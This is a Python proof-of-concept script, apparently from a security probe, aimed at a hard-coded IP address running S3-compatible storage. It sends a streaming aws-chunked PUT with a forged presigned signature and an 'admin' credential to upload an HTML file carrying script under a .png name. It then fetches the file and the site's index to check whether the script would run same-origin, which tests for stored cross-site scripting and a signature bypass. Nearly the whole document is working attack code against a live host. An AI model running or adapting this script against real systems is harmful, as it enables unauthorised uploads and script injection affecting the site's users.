import requests, base64, struct, zlib, time, secrets
requests.packages.urllib3.disable_warnings()
P=None  # set to a {'http':..., 'https':...} proxy dict only if required
s=requests.Session(); s.trust_env=False
B='http://42.247.111.130:7080'
def crc32b64(d): return base64.b64encode(struct.pack('>I', zlib.crc32(d)&0xffffffff)).decode()
tag=secrets.token_hex(4)
key=f'i62256-xss-{tag}.png'
print('KEY',key, flush=True)
body=b'<!doctype html><html><body><script>document.title="i62256XSS";</script>i62256-xss-marker</body></html>'
wire=(('%x'%len(body)).encode()+b'\r\n'+body+b'\r\n0\r\nx-amz-checksum-crc32:'+crc32b64(body).encode()+b'\r\n\r\n')
qs=('X-Amz-Algorithm=AWS4-HMAC-SHA256'
    '&X-Amz-Credential=admin%2F20261222%2Fus-east-1%2Fs3%2Faws4_request'
    '&X-Amz-Date=20261222T160000Z&X-Amz-Expires=300&X-Amz-SignedHeaders=host'
    '&X-Amz-Signature='+'c'*64)
H={'X-Amz-Content-Sha256':'STREAMING-UNSIGNED-PAYLOAD-TRAILER','Content-Encoding':'aws-chunked',
   'X-Amz-Decoded-Content-Length':str(len(body)),'X-Amz-Trailer':'x-amz-checksum-crc32',
   'Content-Type':'text/html'}
try:
    r=s.put(B+'/files/'+key+'?'+qs, data=wire, headers=H, proxies=P, timeout=25)
    print('PUT', r.status_code, {k:r.headers.get(k) for k in ('ETag','Server','X-Amz-Id-2')}, r.text[:200].replace('\n',' '), flush=True)
except Exception as e:
    print('PUT ERR', repr(e)[:200], flush=True)
time.sleep(1.2)
for m in ('GET','HEAD'):
    try:
        r=s.request(m, B+'/files/'+key, proxies=P, timeout=15)
        print(m, r.status_code, {k:r.headers.get(k) for k in ('Content-Type','Content-Length','X-Content-Type-Options','Content-Disposition','Content-Security-Policy','Server','ETag','X-Amz-Id-2')})
        if m=='GET': print('BODY', repr(r.content[:200]))
    except Exception as e:
        print(m,'ERR',repr(e)[:200])
    time.sleep(1.2)
# SPA index for same-origin + CSP check
try:
    r=s.get(B+'/', proxies=P, timeout=15)
    print('SPA', r.status_code, {k:r.headers.get(k) for k in ('Content-Type','Content-Security-Policy','X-Content-Type-Options','Server')}, len(r.content))
    print('SPA_BODY_HEAD', r.text[:400].replace('\n',' '))
except Exception as e:
    print('SPA ERR', repr(e)[:200])
open('key.txt','w').write(key)
